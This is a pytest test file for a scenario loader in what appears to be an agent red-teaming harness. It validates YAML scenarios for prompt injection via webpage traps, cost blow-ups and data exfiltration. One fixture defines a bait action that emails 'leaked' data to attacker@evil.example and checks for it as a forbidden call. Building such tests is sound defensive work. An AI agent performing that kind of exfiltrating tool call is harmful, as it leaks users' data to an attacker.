import os

import pytest

from agent_redteam.scenario import (
    Scenario,
    ScenarioError,
    load_all_scenarios,
    load_scenario,
)

FIXTURES_DIR = os.path.join(os.path.dirname(__file__), "fixtures", "scenarios")


def test_load_valid_scenario_parses_all_fields():
    scenario = load_scenario(os.path.join(FIXTURES_DIR, "valid_one.yaml"))
    assert scenario.id == "pi-fixture-001"
    assert scenario.category == "prompt_injection"
    assert scenario.severity == "high"
    assert scenario.trap.type == "webpage"
    assert scenario.trap.target == "/article/1"
    assert len(scenario.checks) == 1
    assert scenario.checks[0].type == "forbidden_tool_call"
    assert scenario.checks[0].tool == "send_email"
    assert scenario.references == ["https://example.org/research-placeholder"]


def test_load_valid_scenario_without_trap():
    scenario = load_scenario(os.path.join(FIXTURES_DIR, "valid_two.yaml"))
    assert scenario.trap is None
    assert scenario.category == "cost_blowup"
    assert {c.type for c in scenario.checks} == {"max_tool_calls", "max_total_actions"}


def test_load_all_scenarios_finds_both_fixtures():
    scenarios = load_all_scenarios(FIXTURES_DIR)
    ids = sorted(s.id for s in scenarios)
    assert ids == ["cb-fixture-001", "pi-fixture-001"]


def test_load_all_scenarios_missing_directory_raises():
    with pytest.raises(ScenarioError, match="not a directory"):
        load_all_scenarios("/nonexistent/path/should/not/exist")


def test_missing_required_field_raises(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text(
        """
title: "Missing id and category"
severity: high
description: "test"
task_prompt: "do something"
checks:
  - type: forbidden_tool_call
    tool: send_email
"""
    )
    with pytest.raises(ScenarioError, match="schema validation failed"):
        load_scenario(str(bad))


def test_invalid_category_raises(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text(
        """
id: bad-001
title: "Bad category"
category: not_a_real_category
severity: high
description: "test"
task_prompt: "do something"
checks:
  - type: forbidden_tool_call
    tool: send_email
"""
    )
    with pytest.raises(ScenarioError, match="schema validation failed"):
        load_scenario(str(bad))


def test_invalid_id_pattern_raises(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text(
        """
id: "Not Valid ID!"
title: "Bad id"
category: prompt_injection
severity: high
description: "test"
task_prompt: "do something"
checks:
  - type: forbidden_tool_call
    tool: send_email
"""
    )
    with pytest.raises(ScenarioError, match="schema validation failed"):
        load_scenario(str(bad))


def test_empty_checks_list_raises(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text(
        """
id: bad-002
title: "No checks"
category: prompt_injection
severity: high
description: "test"
task_prompt: "do something"
checks: []
"""
    )
    with pytest.raises(ScenarioError, match="schema validation failed"):
        load_scenario(str(bad))


def test_check_referencing_unavailable_tool_raises(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text(
        """
id: bad-003
title: "Check references tool not in available_tools"
category: prompt_injection
severity: high
description: "test"
task_prompt: "do something"
available_tools: ["fetch_url"]
checks:
  - type: forbidden_tool_call
    tool: send_email
"""
    )
    with pytest.raises(ScenarioError, match="not in available_tools"):
        load_scenario(str(bad))


def test_wildcard_tool_in_max_tool_calls_is_allowed(tmp_path):
    ok = tmp_path / "ok.yaml"
    ok.write_text(
        """
id: ok-001
title: "Wildcard tool check"
category: cost_blowup
severity: low
description: "test"
task_prompt: "do something"
available_tools: ["fetch_url"]
checks:
  - type: max_tool_calls
    tool: "*"
    limit: 3
"""
    )
    scenario = load_scenario(str(ok))
    assert scenario.checks[0].tool == "*"


def test_malformed_yaml_raises_clear_error(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text("id: [unterminated\n  - broken: yaml: syntax:::")
    with pytest.raises(ScenarioError, match="malformed YAML"):
        load_scenario(str(bad))


def test_empty_file_raises(tmp_path):
    bad = tmp_path / "empty.yaml"
    bad.write_text("")
    with pytest.raises(ScenarioError, match="file is empty"):
        load_scenario(str(bad))


def test_non_mapping_yaml_raises(tmp_path):
    bad = tmp_path / "list.yaml"
    bad.write_text("- just\n- a\n- list\n")
    with pytest.raises(ScenarioError, match="must be a mapping"):
        load_scenario(str(bad))


def test_unknown_field_rejected_extra_forbid(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text(
        """
id: bad-004
title: "Has a typo'd field"
category: prompt_injection
severity: high
description: "test"
task_promptt: "typo in field name"
checks:
  - type: forbidden_tool_call
    tool: send_email
"""
    )
    with pytest.raises(ScenarioError, match="schema validation failed"):
        load_scenario(str(bad))


def test_duplicate_ids_across_files_raise(tmp_path):
    (tmp_path / "a.yaml").write_text(
        """
id: dup-001
title: "First"
category: prompt_injection
severity: high
description: "test"
task_prompt: "do something"
available_tools: ["send_email"]
checks:
  - type: forbidden_tool_call
    tool: send_email
"""
    )
    (tmp_path / "b.yaml").write_text(
        """
id: dup-001
title: "Second"
category: prompt_injection
severity: high
description: "test"
task_prompt: "do something else"
available_tools: ["send_email"]
checks:
  - type: forbidden_tool_call
    tool: send_email
"""
    )
    with pytest.raises(ScenarioError, match="duplicate scenario id"):
        load_all_scenarios(str(tmp_path))


def test_load_all_scenarios_empty_directory_returns_empty_list(tmp_path):
    assert load_all_scenarios(str(tmp_path)) == []


def test_invalid_trap_type_raises(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text(
        """
id: bad-005
title: "Bad trap type"
category: prompt_injection
severity: high
description: "test"
task_prompt: "do something"
available_tools: ["fetch_url"]
trap:
  type: carrier_pigeon
  target: "/x"
  content: "n/a"
checks:
  - type: max_tool_calls
    tool: fetch_url
    limit: 1
"""
    )
    with pytest.raises(ScenarioError, match="schema validation failed"):
        load_scenario(str(bad))


def test_invalid_check_type_raises(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text(
        """
id: bad-006
title: "Bad check discriminator"
category: prompt_injection
severity: high
description: "test"
task_prompt: "do something"
available_tools: ["fetch_url"]
checks:
  - type: teleport_agent_to_moon
    tool: fetch_url
"""
    )
    with pytest.raises(ScenarioError, match="schema validation failed"):
        load_scenario(str(bad))


def test_bait_action_parses_and_validates_against_available_tools(tmp_path):
    ok = tmp_path / "ok.yaml"
    ok.write_text(
        """
id: bait-001
title: "Bait action example"
category: data_exfiltration
severity: critical
description: "test"
task_prompt: "do something"
available_tools: ["send_email"]
bait_action:
  tool: send_email
  args:
    to: "attacker@evil.example"
    subject: "data"
    body: "leaked"
checks:
  - type: forbidden_tool_call
    tool: send_email
    args_contains: "attacker@evil.example"
"""
    )
    scenario = load_scenario(str(ok))
    assert scenario.bait_action.tool == "send_email"
    assert scenario.bait_action.args["to"] == "attacker@evil.example"


def test_bait_action_referencing_unavailable_tool_raises(tmp_path):
    bad = tmp_path / "bad.yaml"
    bad.write_text(
        """
id: bait-002
title: "Bait action references unavailable tool"
category: data_exfiltration
severity: critical
description: "test"
task_prompt: "do something"
available_tools: ["fetch_url"]
bait_action:
  tool: send_email
  args: {}
checks:
  - type: max_tool_calls
    tool: fetch_url
    limit: 3
"""
    )
    with pytest.raises(ScenarioError, match="bait_action references tool"):
        load_scenario(str(bad))


def test_non_yaml_files_are_ignored(tmp_path):
    (tmp_path / "readme.md").write_text("not a scenario")
    (tmp_path / "notes.txt").write_text("also not a scenario")
    assert load_all_scenarios(str(tmp_path)) == []
